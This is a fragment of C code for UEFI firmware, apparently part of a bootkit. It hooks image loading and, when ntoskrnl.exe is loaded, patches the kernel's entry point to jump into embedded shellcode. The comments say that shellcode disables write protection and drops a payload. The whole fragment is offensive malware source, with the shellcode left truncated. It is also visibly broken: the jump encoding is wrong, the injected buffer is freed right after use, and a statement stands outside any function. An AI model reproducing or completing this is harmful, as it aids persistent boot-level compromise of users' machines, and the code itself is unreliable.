#include <Uefi.h>
#include <Library/BaseMemoryLib.h>
#include <Library/UefiBootServicesTableLib.h>

// Example shellcode (x86-64; disable WP, drop payload - conceptual, not real exploit)
UINT8 Shellcode[] = {
  0x65, 0x48, 0x8B, 0x04, 0x25, 0x28, 0x00, 0x00, 0x00,  // mov rax, gs:[0x28] (KPCR)
  0x48, 0x89, 0xC7,                                      // mov rdi, rax
  // ... (full: patch CR0 WP bit, allocate/exec payload)
  0xC3                                                   // ret
};
UINTN ShellcodeSize = sizeof(Shellcode);

// In hooked LoadImage (from #2)
EFI_STATUS
EFIAPI
InjectPayload (
  IN EFI_HANDLE  ImageHandle
  )
{
  EFI_STATUS Status;
  EFI_LOADED_IMAGE *LoadedImage;
  VOID *ImageBase;
  UINTN ImageSize;
  
  // Get loaded image info
  Status = gBS->HandleProtocol (ImageHandle, &gEfiLoadedImageProtocolGuid, (VOID **)&LoadedImage);
  if (EFI_ERROR(Status)) return Status;
  
  ImageBase = LoadedImage->ImageBase;
  ImageSize = LoadedImage->ImageSize;
  
  // Find injection point (e.g., after PE optional header)
  EFI_IMAGE_DOS_HEADER *DosHeader = (EFI_IMAGE_DOS_HEADER *)ImageBase;
  EFI_IMAGE_NT_HEADERS *NtHeaders = (EFI_IMAGE_NT_HEADERS *)((UINT8 *)ImageBase + DosHeader->e_lfanew);
  UINTN EntryPointRVA = NtHeaders->OptionalHeader.AddressOfEntryPoint;
  
  // Allocate executable buffer (or overwrite .text section)
  VOID *ExecBuffer = AllocatePool (ShellcodeSize);
  if (!ExecBuffer) return EFI_OUT_OF_RESOURCES;
  
  CopyMem (ExecBuffer, Shellcode, ShellcodeSize);
  
  // Relocate shellcode (fix addresses if needed)
  // Example: Patch absolute jumps in shellcode
  
  // Inject: Overwrite near entry point (e.g., jmp to shellcode, then orig)
  UINT8 *TargetAddr = (UINT8 *)ImageBase + EntryPointRVA;
  UINT8 JmpShell[] = {0xFF, 0x25, 0x00, 0x00, 0x00, 0x00};  // jmp [rip+0]
  UINT32 RelocOffset = (UINT32)((UINTN)ExecBuffer - (UINTN)TargetAddr - 6);
  CopyMem (TargetAddr, JmpShell, sizeof(JmpShell));
  CopyMem (TargetAddr + sizeof(JmpShell), &RelocOffset, sizeof(UINT32));
  
  // Chain to original entry
  // ... (jmp back after shellcode exec)
  
  FreePool (ExecBuffer);  // Or leave resident
  return EFI_SUCCESS;
}

// Call from HookedLoadImage if target matches
if (AsciiStrStr(PathStr, "ntoskrnl.exe") != NULL) {
  InjectPayload (ImageHandle);
}